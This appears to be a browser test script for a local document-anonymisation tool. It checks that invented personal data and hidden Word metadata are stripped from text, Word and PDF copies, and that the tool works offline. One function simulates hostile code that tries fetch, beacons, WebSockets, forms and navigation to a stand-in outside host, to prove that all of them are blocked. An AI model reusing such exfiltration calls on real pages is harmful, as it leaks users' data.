// Proves the promises of the "cover personal data" tool on the built site, with
// the production headers: the document cannot leave the page, the copies hold
// nothing that was covered, and it all works with the network switched off.
//
// Every person and number below is invented.
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import { strFromU8, strToU8, unzipSync, zipSync } from 'fflate';
import { chromium } from 'playwright-core';
import { chromePath, serveDist } from './lib/serve-dist.mjs';

const START_TIMEOUT = 90000;
const OUTSIDE = 'https://outside.example';

const TEXTS = {
  it: {
    route: '/it/ai-lab/anonimizzazione-locale/',
    letter: `Gentile dott.ssa Marini,
le scrivo per mio padre, Osvaldo Bertelli, nato a Imola il 1 gennaio 1950 e residente in via dei Tigli 14, 40100 Bologna.
Il suo codice fiscale è BRTSLD50A01E289E. Il signor Bertelli ha già parlato con Tommaso Righi.
Può chiamarmi al 347 555 0199 oppure scrivere a carla.bertelli@example.com.
L'IBAN è IT60X0542811101000000123456, la targa AB123CD.
Il totale è di 84,37 euro entro il 30 novembre 2026.
Cordiali saluti,
CARLA BERTELLI`,
    covered: ['Marini', 'Osvaldo', 'Bertelli', 'BERTELLI', 'CARLA', 'Righi', 'Imola', '1 gennaio 1950', 'Tigli', '40100', 'BRTSLD50A01E289E', '347 555 0199', 'carla.bertelli', 'IT60X0542811101000000123456', 'AB123CD'],
    kept: ['Gentile', 'mio padre', '84,37 euro entro il 30 novembre 2026', 'Cordiali saluti'],
    label: /\[PERSONA \d+\]/,
  },
  en: {
    route: '/ai-lab/local-anonymisation/',
    letter: `Dear Dr Marlow,
I am writing for my father, Edwin Harlow, born in Leeds on 1 January 1950, who lives at 14 Linden Road, LS1 4AB.
Mr Harlow has already spoken to Thomas Reed.
You can call me on 020 7946 0958 or write to clara.harlow@example.com.
The IBAN is GB33BUKB20201555555555.
The total is 84.37 pounds by 30 November 2026.
Kind regards,
CLARA HARLOW`,
    covered: ['Marlow', 'Edwin', 'Harlow', 'HARLOW', 'CLARA', 'Reed', 'Leeds', '1 January 1950', 'Linden', 'LS1 4AB', '020 7946 0958', 'clara.harlow', 'GB33BUKB20201555555555'],
    kept: ['my father', '84.37 pounds by 30 November 2026', 'Kind regards'],
    label: /\[PERSON \d+\]/,
  },
};

const escapeXml = (text) => text.replace(/&/g, '&amp;').replace(/</g, '&lt;');

// Word hides data in many places: each one gets a word that must not come out.
const HIDDEN = ['SecretAuthor', 'SecretComment', 'SecretDeleted', 'SecretMove', 'secret-link', 'SecretField', 'SecretPicture', 'SecretBookmark', 'SecretXml', 'SecretChange'];
function wordFile(letter) {
  const paragraphs = letter.split('\n').map((line) => {
    // Word often cuts a word between two runs: covers have to join them.
    const middle = Math.floor(line.length / 2);
    return `<w:p w:rsidR="00AA00AA"><w:r><w:t xml:space="preserve">${escapeXml(line.slice(0, middle))}</w:t></w:r><w:r><w:rPr><w:b/><w:rPrChange w:id="9" w:author="SecretChange"><w:rPr/></w:rPrChange></w:rPr><w:t xml:space="preserve">${escapeXml(line.slice(middle))}</w:t></w:r></w:p>`;
  }).join('');
  const names = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:wps="http://schemas.microsoft.com/office/word/2010/wordprocessingShape" xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"';
  const relation = (id, type, target, more = '') => `<Relationship Id="${id}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" Target="${target}"${more}/>`;
  const files = {
    '[Content_Types].xml': '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>',
    'docProps/core.xml': '<x>SecretAuthor</x>',
    'customXml/item1.xml': '<x>SecretXml</x>',
    'word/comments.xml': `<w:comments ${names}><w:comment w:id="1" w:author="SecretAuthor"><w:p><w:r><w:t>SecretComment</w:t></w:r></w:p></w:comment></w:comments>`,
    'word/media/image1.png': 'SecretPicture',
    'word/header1.xml': `<w:hdr ${names}><w:p><w:r><w:t>Osvaldo Bertelli, Edwin Harlow</w:t></w:r></w:p></w:hdr>`,
    'word/_rels/document.xml.rels': `<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${relation('rId1', 'hyperlink', 'mailto:secret-link@example.com', ' TargetMode="External"')}${relation('rId2', 'header', 'header1.xml')}${relation('rId3', 'image', 'media/image1.png')}</Relationships>`,
    'word/document.xml': `<?xml version="1.0"?><w:document ${names} mc:Ignorable="wps"><w:body>${paragraphs}
      <w:p><w:bookmarkStart w:id="0" w:name="SecretBookmark"/><w:del w:author="SecretAuthor"><w:r><w:delText>SecretDeleted</w:delText></w:r></w:del><w:moveFrom w:author="SecretAuthor"><w:r><w:t>SecretMove</w:t></w:r></w:moveFrom><w:ins w:author="SecretAuthor"><w:r><w:t>Inserted text. </w:t></w:r></w:ins><w:hyperlink r:id="rId1"><w:r><w:t>Link text. </w:t></w:r></w:hyperlink><w:r><w:instrText>SecretField</w:instrText></w:r><w:r><w:rPr><w:vanish/></w:rPr><w:t>Hidden text.</w:t></w:r></w:p>
      <w:p><w:r><mc:AlternateContent><mc:Choice Requires="wps"><w:drawing><wp:docPr id="1" name="x" descr="SecretPicture"/><wps:txbx><w:txbxContent><w:p><w:r><w:t>Text box of Osvaldo Bertelli and Edwin Harlow.</w:t></w:r></w:p></w:txbxContent></wps:txbx></w:drawing></mc:Choice><mc:Fallback><w:pict><w:txbxContent><w:p><w:r><w:t>Text box of Osvaldo Bertelli and Edwin Harlow.</w:t></w:r></w:p></w:txbxContent></w:pict></mc:Fallback></mc:AlternateContent></w:r></w:p>
      <w:sectPr><w:headerReference w:type="default" r:id="rId2"/></w:sectPr></w:body></w:document>`,
  };
  return Buffer.from(zipSync(Object.fromEntries(Object.entries(files).map(([name, content]) => [name, strToU8(content)]))));
}

const { server, base } = await serveDist();
const browser = await chromium.launch({ executablePath: chromePath(), headless: true });

async function pdfFile(letter) {
  const page = await browser.newPage();
  await page.setContent(`<title>SecretAuthor</title><style>p{font:12pt serif;white-space:pre-wrap;kerning:normal}</style><p>${escapeXml(letter)}</p>`);
  const bytes = await page.pdf({ format: 'A4' });
  await page.close();
  return bytes;
}

async function openTool(lang) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 1000 }, acceptDownloads: true, reducedMotion: 'reduce', serviceWorkers: 'block' });
  await context.addInitScript((value) => {
    window.received = [];
    window.addEventListener('message', ({ data }) => window.received.push(data));
    if (window === window.top) localStorage.setItem('codedge:lang', value);
  }, lang);
  const page = await context.newPage();
  await page.goto(base + TEXTS[lang].route);
  const setupRequests = [];
  page.on('request', (request) => setupRequests.push(request.url()));
  await page.locator('[data-prepare]').click();
  await page.locator('.document-cover--started').waitFor({ timeout: START_TIMEOUT });
  assert.ok(setupRequests.every((url) => url.startsWith(base)), 'the engine comes from this site only');
  page.removeAllListeners('request');
  const frame = page.frames().find((item) => item.url().includes('/document-cover/'));
  return { context, page, frame };
}

// A click aims at a point of the screen: it misses if the outer page is still
// scrolling smoothly after the previous step.
async function clickWhenStill(page, target) {
  await target.scrollIntoViewIfNeeded();
  await page.evaluate(() => new Promise((resolve) => {
    let last = scrollY;
    let still = 0;
    const check = () => {
      still = scrollY === last ? still + 1 : 0;
      last = scrollY;
      if (still === 20) resolve();
      else requestAnimationFrame(check);
    };
    requestAnimationFrame(check);
  }));
  await target.click();
}

async function coverFile({ page, frame }, name, buffer) {
  await frame.locator('#document').setInputFiles({ name, mimeType: 'application/octet-stream', buffer });
  await frame.locator('.workspace').waitFor({ timeout: START_TIMEOUT });
  assert.equal(await frame.locator('.button--main').isDisabled(), true, 'the copy waits for the reread');
  // The keyboard, because the outer page may still be scrolling smoothly.
  await frame.locator('#reviewed').press('Space');
  const [download] = await Promise.all([page.waitForEvent('download'), frame.locator('.button--main').press('Enter')]);
  const bytes = await readFile(await download.path());
  await frame.locator('.tools .button').last().press('Enter');
  await frame.locator('.start').waitFor();
  return { name: download.suggestedFilename(), bytes };
}

const hasNone = (text, words, where) => words.forEach((word) => assert.ok(!text.includes(word), `${where} still contains "${word}"`));
const hasAll = (text, words, where) => words.forEach((word) => assert.ok(text.includes(word), `${where} lost "${word}"`));

async function checkCopies(lang) {
  const { letter, covered, kept, label } = TEXTS[lang];
  const pdf = await pdfFile(letter);
  const tool = await openTool(lang);
  const requests = [];
  tool.page.on('request', (request) => requests.push(request.url()));
  await tool.context.setOffline(true);

  const text = await coverFile(tool, 'Bertelli-Harlow.txt', Buffer.from(letter));
  assert.ok(!/Bertelli|Harlow/i.test(text.name), 'the file name gives nobody away');
  hasNone(text.bytes.toString(), covered, `${lang} text`);
  hasAll(text.bytes.toString(), kept, `${lang} text`);
  assert.match(text.bytes.toString(), label);

  const word = unzipSync((await coverFile(tool, 'letter.docx', wordFile(letter))).bytes);
  const xml = Object.entries(word).map(([name, bytes]) => `${name}\n${strFromU8(bytes)}`).join('\n');
  const written = strFromU8(word['word/document.xml']).replace(/<[^>]+>/g, '');
  hasNone(xml, HIDDEN, `${lang} Word`);
  hasNone(written, [...covered, 'Bertelli', 'Harlow'], `${lang} Word`);
  hasNone(strFromU8(word['word/header1.xml']), ['Bertelli', 'Harlow'], `${lang} Word header`);
  hasAll(written, [...kept, 'Inserted text.', 'Link text.', 'Hidden text.', 'Text box of'], `${lang} Word`);

  const copy = (await coverFile(tool, 'letter.pdf', pdf)).bytes;
  const raw = copy.toString('latin1');
  hasNone(raw, ['/Font', '/Info', '/Metadata', '/Author', 'SecretAuthor', ...covered], `${lang} PDF`);
  await tool.frame.locator('#document').setInputFiles({ name: 'again.pdf', mimeType: 'application/pdf', buffer: copy });
  await tool.frame.locator('.warning').first().waitFor();
  assert.equal(await tool.frame.locator('.found input').count(), 0, 'no text is left in the covered PDF');

  assert.deepEqual(requests, [], 'no request leaves while a document is open');
  const received = await tool.page.evaluate(() => window.received);
  assert.ok(received.every((data) => Object.keys(data).join() === 'type'), 'the outer page only receives states');
  await tool.context.close();
  console.log(`PASS ${lang} text, Word and PDF are covered offline, with no request and nothing hidden in the copies`);
}

// Plays the part of hostile code that has managed to run beside the document.
async function checkNoWayOut() {
  const tool = await openTool('en');
  const escaped = [];
  await tool.context.route(`${OUTSIDE}/**`, (route) => {
    escaped.push(route.request().url());
    return route.fulfill({ body: '' });
  });
  const { origin, results } = await tool.frame.evaluate(async (outside) => {
    const succeeds = async (action) => { try { await action(); return true; } catch { return false; } };
    const loads = (tag, url) => new Promise((resolve, reject) => {
      const node = Object.assign(document.createElement(tag), { onload: resolve, onerror: reject, src: url });
      document.body.append(node);
      setTimeout(reject, 1500);
    });
    const link = Object.assign(document.createElement('link'), { rel: 'stylesheet', href: `${outside}/style` });
    document.head.append(link);
    const form = Object.assign(document.createElement('form'), { action: `${outside}/form`, method: 'post' });
    document.body.append(form);
    form.submit();
    navigator.sendBeacon?.(`${outside}/beacon`, 'x');
    window.open(`${outside}/window`);
    return {
      origin: self.origin,
      results: {
        fetchOutside: await succeeds(() => fetch(`${outside}/fetch`, { mode: 'no-cors' })),
        fetchSite: await succeeds(() => fetch('/')),
        socket: await succeeds(() => new Promise((resolve, reject) => {
          const socket = new WebSocket('wss://outside.example/socket');
          socket.onopen = resolve;
          socket.onerror = reject;
        })),
        image: await succeeds(() => loads('img', `${outside}/image`)),
        script: await succeeds(() => loads('script', `${outside}/script`)),
        frame: await succeeds(() => localStorage.setItem('x', 'x')),
        outerPage: await succeeds(() => parent.document.title),
        cookies: await succeeds(() => { document.cookie = 'x=1'; return document.cookie; }),
        code: await succeeds(() => Function('return 1')()),
      },
    };
  }, OUTSIDE);
  assert.equal(origin, 'null');
  Object.entries(results).forEach(([name, worked]) => assert.equal(worked, false, `${name} must stay blocked`));
  await tool.frame.evaluate((outside) => { location.href = `${outside}/navigation`; }, OUTSIDE).catch(() => {});
  await tool.page.waitForTimeout(500);
  assert.deepEqual(escaped, []);
  assert.equal(tool.context.pages().length, 1);
  await tool.context.close();
  console.log('PASS network, storage, forms, windows and navigation stay closed around the document');
}

async function checkReview() {
  const tool = await openTool('it');
  const { frame, page } = tool;
  await frame.locator('#document').setInputFiles({ name: 'old.doc', mimeType: 'application/msword', buffer: Buffer.from('x') });
  await frame.locator('.status--error').waitFor();
  await frame.locator('#document').setInputFiles({ name: 'prova.txt', mimeType: 'text/plain', buffer: Buffer.from('Il signor Rossi vede la maestra. Poi Rossi saluta.') });
  await frame.locator('.workspace').waitFor();
  assert.equal(await frame.locator('.cover').count(), 2);
  await clickWhenStill(page, frame.locator('.word', { hasText: 'maestra' }));
  assert.equal(await frame.locator('.cover').count(), 3);
  await frame.locator('#reviewed').press('Space');
  await clickWhenStill(page, frame.locator('.cover').first());
  assert.equal(await frame.locator('.cover').count(), 1, 'one click uncovers the same name everywhere');
  assert.equal(await frame.locator('#reviewed').isChecked(), false, 'a change asks for a new reread');
  await frame.locator('#extra').fill('vede la');
  await frame.locator('#extra').press('Enter');
  assert.equal(await frame.locator('.cover').count(), 2);
  await frame.locator('.tools .button').last().click();

  const saved = await page.evaluate(async () => (await (await caches.open('document-engine')).keys()).length);
  assert.ok(saved > 0);
  // From the first frame drawn: the button must not flash and nothing may move.
  await page.addInitScript(() => {
    if (window !== window.top) return;
    window.guidePositions = new Set();
    window.buttonSeen = false;
    const watch = () => {
      const guide = document.querySelector('.lab-guide');
      const button = document.querySelector('[data-prepare]');
      if (guide && document.readyState === 'complete') window.guidePositions.add(Math.round(guide.getBoundingClientRect().top + scrollY));
      if (button?.checkVisibility({ visibilityProperty: true })) window.buttonSeen = true;
      requestAnimationFrame(watch);
    };
    watch();
  });
  await page.reload();
  await page.locator('.document-cover--started').waitFor({ timeout: START_TIMEOUT });
  await page.waitForTimeout(300);
  assert.deepEqual(await page.evaluate(() => [window.guidePositions.size, window.buttonSeen]), [1, false], 'opening the tool again moves nothing');
  await page.locator('[data-forget]').click();
  await page.waitForFunction(async () => !(await caches.has('document-engine')));
  await tool.context.close();
  console.log('PASS covers follow the clicks, the engine starts alone on the next visit and can be deleted');
}

try {
  await Promise.all([checkCopies('it'), checkCopies('en')]);
  await Promise.all([checkNoWayOut(), checkReview()]);
} finally {
  await browser.close();
  server.close();
}
